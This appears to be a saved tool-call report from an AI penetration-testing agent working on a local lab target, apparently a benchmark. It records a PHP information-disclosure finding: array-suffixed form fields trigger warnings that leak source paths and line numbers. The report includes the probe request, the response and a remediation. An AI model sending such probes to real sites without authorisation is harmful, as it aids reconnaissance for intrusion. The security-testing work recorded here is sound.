# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Call ID**: 3N5oTHUOroge9E6lvuTlXlU4LIK
- **Identifier**: report_php_info_disclosure

## Parameters

### Parsed Parameters (YAML)

``````````yaml
evidence: 'POST /login.php username=admin&password[]=x → 200, Content-Length 1270, 正文含 ''<b>Warning</b>: htmlspecialchars() expects parameter 1 to be string, array given in <b>/var/www/html/login.php</b> on line <b>27</b>''; POST /contact.php name[]=x&email[]=y&message[]=z → 200, Content-Length 1217, 三条同类警告分别命中 /var/www/html/contact.php line 25 / 26 / 27。两次响应均含 X-Powered-By: PHP/7.4.33。'
parameter: 'POST 表单字段名加数组后缀: password[] / name[] / email[] / message[] (类型混淆)'
payload: username=admin&password[]=x; name[]=x&email[]=y&message[]=z
reproduction: '1) 发送 POST /login.php HTTP/1.1, Host: 127.0.0.1:33085, Content-Type: application/x-www-form-urlencoded, body: username=admin&password[]=x; 2) 响应 200, Content-Length 1270 (正常凭据失败基线为 1123/1135), 在 <h1>Login</h1> 之后输出 PHP 警告, 泄露源码绝对路径 /var/www/html/login.php 与行号 27 (username[] 时命中行 26); 3) 发送 POST /contact.php body: name[]=x&email[]=y&message[]=z, 响应 200, Content-Length 1217 (基线 782), 输出三条 htmlspecialchars() 类型警告, 分别命中 contact.php 行 25/26/27。无需任何认证。'
request: "POST /login.php HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\n\r\nusername=admin&password[]=x"
response: "HTTP/1.1 200 OK\r\nServer: nginx/1.18.0\r\nDate: Sun, 06 Dec 2026 08:38:05 GMT\r\nContent-Type: text/html; charset=UTF-8\r\nConnection: keep-alive\r\nX-Powered-By: PHP/7.4.33\r\nContent-Length: 1270\r\n\r\n<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n    <meta charset=\"UTF-8\">\n    <meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">\n    <title>Login</title>\n    <link rel=\"stylesheet\" href=\"style.css\">\n</head>\n<body>\n    <div class=\"sidebar\">\n        <div class=\"logo\">\n            <img src=\"images/logo.png\" width=\"120\" height=\"100\">\n        </div>\n        <ul>\n            <li><a href=\"/home.php\">Home</a></li>\n            <li><a href=\"/about.php\">About</a></li>\n            <li><a href=\"/contact.php\">Contact</a></li>\n            <li><a href=\"/login.php\">Login</a></li>\n        </ul>\n    </div>\n    <div class=\"content\">\n        <h1>Login</h1>\n        <br />\n<b>Warning</b>:  htmlspecialchars() expects parameter 1 to be string, array given in <b>/var/www/html/login.php</b> on line <b>27</b><br />\n        <form action=\"login.php\" method=\"post\">\n            <label for=\"username\">Username:</label>\n            <input type=\"text\" id=\"username\" name=\"username\" required>\n\n            <label for=\"password\">Password:</label>\n            <input type=\"password\" id=\"password\" name=\"password\" required>\n\n            <input type=\"submit\" value=\"Login\">\n        </form>\n        <p>Incorrect username/password</p>    </div>\n</body>\n</html>"
runtime_id: 600acb6a-587c-4b21-8447-1e65c1c23c08
severity: middle
solution: '生产环境关闭 display_errors 与 display_startup_errors (php.ini: display_errors=Off) 并将错误写入服务端日志; 对所有外部输入在使用前做类型校验 (is_string / 强制转换), 不把 $_POST 数组直接传给 htmlspecialchars; 对外错误页统一为通用提示。'
summary: login.php 与 contact.php 在表单字段以数组形式提交时, PHP 将 htmlspecialchars() 类型警告直接输出到 HTTP 响应体, 暴露 (1) 应用源码绝对路径 /var/www/html/, (2) 源码文件名与行号 (login.php 26/27, contact.php 25/26/27), (3) 参数处理顺序与所用函数。攻击者无需认证即可稳定复现, 可用于推断源码结构与定向构造后续攻击; 同时证明 display_errors 在生产环境开启, 任意后续 PHP 错误也会向客户端泄露内部细节。
target: http://127.0.0.1:33085
title: PHP 警告信息泄露 (display_errors 开启, 泄露绝对路径与源码行号) / PHP error message information disclosure
type: info-exposure
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "save_risk",
  "operation_status": "completed",
  "risk_hash": "4018df7245808826bb7cb31d32f5e6ca"
}

OBSERVATIONS:
[risk][WARNING] PHP error message information disclosure | Type: info-exposure


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskf08869ee-2190-47c8-87c2-c7375f4325f5_证据沉淀与风险上报/tool_calls/3_cybersecurity-risk_report_php_info_disclosure/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskf08869ee-2190-47c8-87c2-c7375f4325f5_证据沉淀与风险上报/tool_calls/3_cybersecurity-risk_report_php_info_disclosure/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskf08869ee-2190-47c8-87c2-c7375f4325f5_证据沉淀与风险上报/tool_calls/3_cybersecurity-risk_report_php_info_disclosure/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskf08869ee-2190-47c8-87c2-c7375f4325f5_证据沉淀与风险上报/tool_calls/3_cybersecurity-risk_report_php_info_disclosure/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskf08869ee-2190-47c8-87c2-c7375f4325f5_证据沉淀与风险上报/tool_calls/3_cybersecurity-risk_report_php_info_disclosure/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskf08869ee-2190-47c8-87c2-c7375f4325f5_证据沉淀与风险上报/tool_calls/3_cybersecurity-risk_report_php_info_disclosure/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskf08869ee-2190-47c8-87c2-c7375f4325f5_证据沉淀与风险上报/tool_calls/3_cybersecurity-risk_report_php_info_disclosure/manifest.json)
